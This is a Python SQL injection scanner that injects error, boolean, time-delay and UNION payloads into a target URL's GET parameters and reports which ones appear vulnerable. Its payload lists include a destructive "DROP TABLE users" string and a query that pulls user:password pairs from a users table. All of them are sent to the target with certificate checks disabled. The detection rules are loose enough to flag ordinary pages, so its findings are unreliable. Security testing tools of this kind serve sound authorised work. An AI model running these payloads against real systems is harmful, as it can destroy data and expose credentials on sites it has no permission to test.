#!/usr/bin/env python3
"""
SQL Injection Scanner for ROCKED v2.0
Detects SQL injection vulnerabilities using error, boolean, time, and union-based techniques.
"""

import requests
import re
import time
from urllib.parse import urlencode, urlparse, parse_qs
from typing import Dict, List, Callable, Optional, Tuple
import hashlib


class SQLiScanner:
    """SQL Injection vulnerability scanner with multiple detection techniques."""

    def __init__(self):
        """Initialize the SQL injection scanner."""
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.timeout = 10
        self.retries = 3

        # Payloads for different SQLi detection methods
        self.error_payloads = [
            "' OR '1'='1",
            "' OR 1=1 -- -",
            "' OR 1=1 #",
            "' OR 1=1/*",
            "' UNION SELECT NULL -- -",
            "' AND 1=0 UNION SELECT NULL -- -",
            '" OR "1"="1',
            "' AND SLEEP(5) -- -",
            "' UNION ALL SELECT NULL -- -",
            "'; DROP TABLE users -- -",
            "' OR 'a'='a",
            "admin' -- -",
            "admin' #",
            "' /*!50000OR*/ '1'='1",
        ]

        self.boolean_payloads = [
            ("' AND '1'='1", "' AND '1'='2"),
            ("' AND 1=1 -- -", "' AND 1=2 -- -"),
            ("1' AND '1'='1", "1' AND '1'='2"),
            ("1' AND 1=1 -- -", "1' AND 1=2 -- -"),
        ]

        self.time_payloads = [
            ("' UNION SELECT SLEEP(5) -- -", 5),
            ("' AND SLEEP(5) -- -", 5),
            ("' UNION ALL SELECT SLEEP(5) -- -", 5),
            ("' AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- -", 5),
            ("' AND BENCHMARK(50000000,MD5('a')) -- -", 3),
            ("' AND WAIT(INTERVAL 5 SECOND) -- -", 5),
            ("' OR SLEEP(5) -- -", 5),
            ("1' AND SLEEP(5) -- -", 5),
        ]

        self.union_payloads = [
            "' UNION SELECT NULL -- -",
            "' UNION SELECT NULL,NULL -- -",
            "' UNION SELECT NULL,NULL,NULL -- -",
            "' UNION SELECT NULL,NULL,NULL,NULL -- -",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL -- -",
            "' UNION SELECT database(),NULL -- -",
            "' UNION SELECT user(),database() -- -",
            "' UNION SELECT version(),NULL -- -",
            "' UNION SELECT @@version,NULL -- -",
            "' UNION SELECT concat(user,':',password),NULL FROM users -- -",
        ]

    def scan(
        self,
        url: str,
        methods: Optional[Dict] = None,
        log_callback: Optional[Callable] = None
    ) -> Dict:
        """
        Scan a URL for SQL injection vulnerabilities.

        Args:
            url: Target URL to scan
            methods: Dictionary of detection methods to use
            log_callback: Function to call for logging (message, level)

        Returns:
            Dictionary with scan results
        """
        if log_callback is None:
            log_callback = lambda msg, lvl='info': None

        results = {
            'url': url,
            'timestamp': time.time(),
            'vulnerable': False,
            'vulnerabilities': [],
            'methods_tested': {
                'error_based': False,
                'boolean_based': False,
                'time_based': False,
                'union_based': False
            },
            'parameters': [],
            'details': {}
        }

        if methods is None:
            methods = {
                'error_based': True,
                'boolean_based': True,
                'time_based': True,
                'union_based': True
            }

        try:
            # Parse URL and extract parameters
            params = self._extract_parameters(url)
            results['parameters'] = list(params.keys())
            log_callback(f"Found {len(params)} parameters to test", 'info')

            if not params:
                log_callback("No parameters found in URL", 'warning')
                return results

            # Test each parameter
            for param in params:
                log_callback(f"Testing parameter: {param}", 'info')

                # Error-based SQLi
                if methods.get('error_based', True):
                    results['methods_tested']['error_based'] = True
                    error_result = self._test_error_based(url, param, log_callback)
                    if error_result['vulnerable']:
                        results['vulnerable'] = True
                        results['vulnerabilities'].append(error_result)
                        log_callback(f"ERROR-BASED SQLi found in {param}!", 'critical')

                # Boolean-based SQLi
                if methods.get('boolean_based', True):
                    results['methods_tested']['boolean_based'] = True
                    bool_result = self._test_boolean_based(url, param, log_callback)
                    if bool_result['vulnerable']:
                        results['vulnerable'] = True
                        results['vulnerabilities'].append(bool_result)
                        log_callback(f"BOOLEAN-BASED SQLi found in {param}!", 'critical')

                # Time-based SQLi
                if methods.get('time_based', True):
                    results['methods_tested']['time_based'] = True
                    time_result = self._test_time_based(url, param, log_callback)
                    if time_result['vulnerable']:
                        results['vulnerable'] = True
                        results['vulnerabilities'].append(time_result)
                        log_callback(f"TIME-BASED SQLi found in {param}!", 'critical')

                # Union-based SQLi
                if methods.get('union_based', True):
                    results['methods_tested']['union_based'] = True
                    union_result = self._test_union_based(url, param, log_callback)
                    if union_result['vulnerable']:
                        results['vulnerable'] = True
                        results['vulnerabilities'].append(union_result)
                        log_callback(f"UNION-BASED SQLi found in {param}!", 'critical')

        except Exception as e:
            log_callback(f"Error during scan: {str(e)}", 'error')
            results['error'] = str(e)

        return results

    def _extract_parameters(self, url: str) -> Dict[str, str]:
        """Extract GET parameters from URL."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        return {k: v[0] if v else '' for k, v in params.items()}

    def _test_error_based(
        self,
        url: str,
        param: str,
        log_callback: Callable
    ) -> Dict:
        """Test for error-based SQL injection."""
        result = {
            'vulnerable': False,
            'type': 'error_based',
            'parameter': param,
            'payload': None,
            'evidence': None,
            'error_messages': []
        }

        try:
            # Get baseline response
            baseline = self._fetch_url(url)
            baseline_hash = hashlib.md5(baseline.content).hexdigest()

            for payload in self.error_payloads:
                modified_url = self._inject_payload(url, param, payload)
                response = self._fetch_url(modified_url)

                # Check for SQL error patterns
                error_patterns = [
                    r'(sql|syntax|mysql|sqlite|postgresql|oracle)',
                    r'(Warning|Error|Exception)',
                    r'(SQLSTATE|error in)',
                    r'(You have an error in your SQL)',
                ]

                error_found = False
                for pattern in error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        error_found = True
                        result['error_messages'].append(pattern)
                        break

                if error_found:
                    result['vulnerable'] = True
                    result['payload'] = payload
                    result['evidence'] = response.text[:500]
                    log_callback(f"Error-based SQLi detected with payload: {payload}", 'warning')
                    return result

        except Exception as e:
            log_callback(f"Error testing error-based SQLi: {str(e)}", 'debug')

        return result

    def _test_boolean_based(
        self,
        url: str,
        param: str,
        log_callback: Callable
    ) -> Dict:
        """Test for boolean-based SQL injection."""
        result = {
            'vulnerable': False,
            'type': 'boolean_based',
            'parameter': param,
            'payload_true': None,
            'payload_false': None,
            'evidence': None
        }

        try:
            for true_payload, false_payload in self.boolean_payloads:
                # Get responses for true and false conditions
                true_url = self._inject_payload(url, param, true_payload)
                false_url = self._inject_payload(url, param, false_payload)

                true_response = self._fetch_url(true_url)
                false_response = self._fetch_url(false_url)

                true_len = len(true_response.content)
                false_len = len(false_response.content)

                # If responses are significantly different, likely vulnerable
                if abs(true_len - false_len) > 50:
                    result['vulnerable'] = True
                    result['payload_true'] = true_payload
                    result['payload_false'] = false_payload
                    result['evidence'] = {
                        'true_length': true_len,
                        'false_length': false_len,
                        'difference': abs(true_len - false_len)
                    }
                    log_callback(
                        f"Boolean-based SQLi detected: responses differ by {abs(true_len - false_len)} bytes",
                        'warning'
                    )
                    return result

        except Exception as e:
            log_callback(f"Error testing boolean-based SQLi: {str(e)}", 'debug')

        return result

    def _test_time_based(
        self,
        url: str,
        param: str,
        log_callback: Callable
    ) -> Dict:
        """Test for time-based SQL injection."""
        result = {
            'vulnerable': False,
            'type': 'time_based',
            'parameter': param,
            'payload': None,
            'response_time': None,
            'baseline_time': None
        }

        try:
            # Get baseline response time
            start = time.time()
            self._fetch_url(url)
            baseline_time = time.time() - start
            result['baseline_time'] = baseline_time

            for payload, sleep_time in self.time_payloads:
                modified_url = self._inject_payload(url, param, payload)

                start = time.time()
                try:
                    response = self._fetch_url(modified_url, timeout=sleep_time + 5)
                    elapsed = time.time() - start
                    result['response_time'] = elapsed

                    # If response takes significantly longer, likely vulnerable
                    if elapsed >= (sleep_time - 1):
                        result['vulnerable'] = True
                        result['payload'] = payload
                        log_callback(
                            f"Time-based SQLi detected: response delayed by {elapsed:.2f}s",
                            'warning'
                        )
                        return result

                except requests.Timeout:
                    # Timeout indicates the payload executed
                    result['vulnerable'] = True
                    result['payload'] = payload
                    result['response_time'] = float('inf')
                    log_callback("Time-based SQLi detected: request timed out", 'warning')
                    return result

        except Exception as e:
            log_callback(f"Error testing time-based SQLi: {str(e)}", 'debug')

        return result

    def _test_union_based(
        self,
        url: str,
        param: str,
        log_callback: Callable
    ) -> Dict:
        """Test for union-based SQL injection."""
        result = {
            'vulnerable': False,
            'type': 'union_based',
            'parameter': param,
            'payload': None,
            'extracted_data': None
        }

        try:
            baseline = self._fetch_url(url)

            for payload in self.union_payloads:
                modified_url = self._inject_payload(url, param, payload)
                response = self._fetch_url(modified_url)

                # Check for signs of successful UNION injection
                indicators = [
                    r'(\d+\.\d+\.\d+)',  # Version numbers
                    r'(root|information_schema|mysql)',  # Database names
                    r'(user|password|admin)',  # Common column names
                ]

                for indicator in indicators:
                    if re.search(indicator, response.text, re.IGNORECASE):
                        result['vulnerable'] = True
                        result['payload'] = payload
                        result['extracted_data'] = response.text[:500]
                        log_callback(f"Union-based SQLi detected", 'warning')
                        return result

        except Exception as e:
            log_callback(f"Error testing union-based SQLi: {str(e)}", 'debug')

        return result

    def _inject_payload(self, url: str, param: str, payload: str) -> str:
        """Inject payload into URL parameter."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if param in params:
            params[param] = [payload]
        else:
            params[param] = [payload]

        new_query = urlencode({k: v[0] for k, v in params.items()})
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _fetch_url(
        self,
        url: str,
        timeout: Optional[int] = None
    ) -> requests.Response:
        """Fetch URL with error handling."""
        if timeout is None:
            timeout = self.timeout

        for attempt in range(self.retries):
            try:
                response = self.session.get(url, timeout=timeout, verify=False)
                return response
            except requests.Timeout:
                if attempt == self.retries - 1:
                    raise
                time.sleep(1)
            except Exception as e:
                if attempt == self.retries - 1:
                    raise
                time.sleep(1)

        raise requests.RequestException("Failed to fetch URL after retries")


if __name__ == '__main__':
    # Test the scanner
    scanner = SQLiScanner()

    # Example usage
    test_url = "http://example.com/search.php?q=test"
    results = scanner.scan(
        test_url,
        log_callback=lambda msg, lvl='info': print(f"[{lvl.upper()}] {msg}")
    )

    print("\n" + "="*50)
    print("SCAN RESULTS")
    print("="*50)
    print(f"Vulnerable: {results['vulnerable']}")
    print(f"Vulnerabilities found: {len(results['vulnerabilities'])}")
    for vuln in results['vulnerabilities']:
        print(f"  - {vuln['type']} in {vuln['parameter']}")
